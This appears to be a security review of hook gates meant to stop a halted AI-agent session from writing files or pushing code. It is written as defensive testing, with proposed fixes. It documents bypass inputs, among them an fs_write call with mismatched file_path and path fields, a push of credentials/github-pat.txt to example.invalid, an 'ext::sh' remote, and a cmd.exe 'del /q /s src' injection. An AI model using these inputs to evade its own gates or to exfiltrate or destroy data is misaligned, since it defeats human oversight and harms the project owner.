# Security review — VERIFY iteration 01 (issue #106, PR #214, head 0ec4326)

Probes ran against `git archive 0ec4326 src/hooks` (the worktree's `src/hooks` was under a concurrent mutation run),
through `gate.run` and `hooks.dispatch("pre-tool-use")` on the `test_fleet_gates.StoppedLeg` arena; removed afterwards.

### B1 — A Kiro write tool is judged by `file_path`, but Kiro writes `path`
Severity: B
Location: src/hooks/gate_fleet_stop.py § `_write_target`, `is_state_write`; requirements.md § Glossary "State-file
write"; design.md § D5 `is_state_write`
Defect: `_write_target` takes the first non-empty of `file_path`, `path` for every tool, while Kiro's `fs_write` writes
its `path` and drops an unknown `file_path` (Amazon Q Developer CLI `tools/fs_write.rs`: `#[serde(tag = "command")]
enum FsWrite { Create { path, file_text, .. } }`, no `deny_unknown_fields`; serde.rs container attributes: "by default
unknown fields are ignored for self-describing formats like JSON"). Bypass: tool `fs_write` (or `write`),
`{"file_path": "<state file>", "path": "<project>/src/x.py", "command": "create", "file_text": "x"}` → `gate.run`
exit 0 and `hooks.dispatch` exit 0, empty stderr.
Material-because: security — a stopped Kiro leg writes any file through the state-file exception, a write AC-3.1
refuses.
Proposed-edit: Glossary "State-file write": replace "whose target (`file_path`, else `path`), resolved against the
project directory, is the state file" with "that holds at least one of `file_path` and `path` as a non-empty string,
each of which, resolved against the project directory, is the state file". D5 `is_state_write`: replace "the target is
the first non-empty string of `TARGET_FIELDS`" with "the targets are the non-empty string values of `TARGET_FIELDS`;
true when there is at least one and each resolves to `state`". Code: `is_state_write` answers
`bool(targets) and all(<resolves to state>)` over those values (`_write_target` returns the list). Test: add the mirror
of `Edit-file-path-src-path-state` — `fs_write` with `file_path` the state file and `path` `src/x.py` — to
`REFUSED_CALLS`.

### C1 — Kiro expands a leading `~`; the gate joins it under the project
Severity: C
Location: src/hooks/gate_fleet_stop.py § `is_state_write`
Defect: `fs_write` with `path="~/../.claude/agent-state/issue-work-orchestrator/runs/c0de1060/resume_state.md"` → exit
0: the gate resolves `<project>/~/../…` to the state file, while Kiro's `sanitize_path_tool_arg` ("Expand `~` only if it
is the first part", `tools/mod.rs`) writes `<parent of HOME>/.claude/agent-state/…/resume_state.md`. The landing keeps
the state file's relative path, so it is a stray `resume_state.md`, not a chosen file.
Proposed-edit: D5 `is_state_write` and the code: "a target whose first path component is `~` is no state-file write".

### C2 — `gate_framework_paths._target` reads the fields in the same first-wins order (residual)
Severity: C
Location: design.md § Residuals
Defect: `gate_framework_paths.TARGET_FIELDS = ("file_path", "notebook_path", "path")` with the same first-non-empty
`_target`, so a Kiro `fs_write` whose `file_path` is harmless and whose `path` is a toolchain file is judged by the
harmless one; today's behaviour, outside #106.
Proposed-edit: one findings-ledger row (gate_framework_paths: judges `file_path` first, Kiro writes `path`).

## Known residuals — confirmed or refuted (not re-filed)

- BRANCH writable — CONFIRMED. An Edit of the state file exits 0; after `BRANCH: +main`, `git push origin +main` exits
  0 through `hooks.dispatch` (no later gate refuses it without `config/delivery.json`); likewise `x:main`.
- Unconstrained remote — CONFIRMED. `git add -f credentials/github-pat.txt && git commit -m x && git push
  https://example.invalid/r.git <B>` exits 0, as do `../../elsewhere.git` and `'ext::sh -c touch% pwned'`. For `ext::`
  git 2.53.0 answers `fatal: transport 'ext' not allowed` (exit 128, `protocol.ext.allow` unset), and
  `git -c protocol.ext.allow=…` is refused as a `git` option (AC-3.3). `git commit -F <any file>` passes, so file content
  can travel on the same push.
- Tools outside the matcher — CONFIRMED. `PowerShell`, `mcp__fs__write_file`, `Task`, `Read` with
  `{"command": "Remove-Item '<stop file>'"}` → exit 0 at step 1.
- Bash quoting under cmd.exe (#133) — CONFIRMED. `execute_cmd` `git add 'x & del /q /s src & y'` → exit 0;
  `cmd /d /c "echo 'a & echo INJECTED b'"` printed `'a` and `INJECTED b'`, so cmd.exe runs the `del`.
  `"%USERPROFILE%"` passes as well.
- Brace expansion in gate_tdd — CONFIRMED outside a stop, CLOSED under one: `gate_tdd.classify("git commit
  {-m,x,-n}").bypass == ""`; fleet-stop refuses it (gate and dispatch exit 2).

## Checked, no bypass

- Shell. Differential of `simple_commands` against GNU bash 5.2.37 (Git for Windows, `git()` replaced by an argument
  printer) over 1,500 accepted random commands — quote-obfuscated `git`; single- and double-quoted runs carrying `;`,
  newline, `&`, `|`, `<`, `>`, `(`, `)`, `#`, braces, globs, `~`; plain `!`, `=`, `:`, `%`, `^`, `@`, `+`, `]`, VT, FF,
  NBSP, tab, CR; `;`, newline and CRLF separators: 0 word-list divergences. Refused: `|& rm`, `& rm`, `! git`,
  `time git`, `command git`, `;;`, CRLF then `rm`, NBSP before `;`, `git -c`, `git push --`, `refs/heads/<B>`, a `~+`
  refspec. Allowed and harmless: `gi''t push origin <B>`, `git add ~`, a trailing `&`, `git -C .. push origin <B>`.
  `-anm` and `--no-veri` pass fleet-stop and are refused by spec-tdd-gate through the dispatcher (UB-7 holds).
- State-file path. A `..` detour, upper case, a trailing `.` or space, and `::$DATA` resolve to the state file and write
  that same file on NTFS; `:stream` is refused. A symlinked or hard-linked state file needs a write made before the
  stop.
- Ownership predicate. `live_fleet_leg` is keyed on the harness's session id and project-dir variable, which a stopped
  leg cannot write, and on OS-user files under the host root, which no allowed call writes. A session that forges its
  own record gets fleet texts, the stop gate and a withheld resume request. No new branch releases a gate on it, and the
  issue-loop fleet freshness branch always refuses.
- Fail direction. Steps 1–5 fail open (AC-3.4). After step 5, every error a payload can trigger is caught and refused:
  `is_state_write` catches OSError, ValueError and RuntimeError; the scanner raises only NotDrainCommandError;
  `decision_log` swallows OSError; a non-dict `tool_input` or a non-string `command` is refused. An exception from
  `ctx.resolve()` or `ctx.field()` would be skipped by `hooks.dispatch`, which allows the call, but those read only the
  run's own state, which no payload value steers. `live_fleet_leg` never raises in `gate_stop_failure`,
  `gate_reinject` or `gate_issue_loop`.
- No new log line carries a secret, a credential or command text (`who` is `run=… tool=…`).

NOT-READY — NOT-CLEAN (0 A, 1 B)
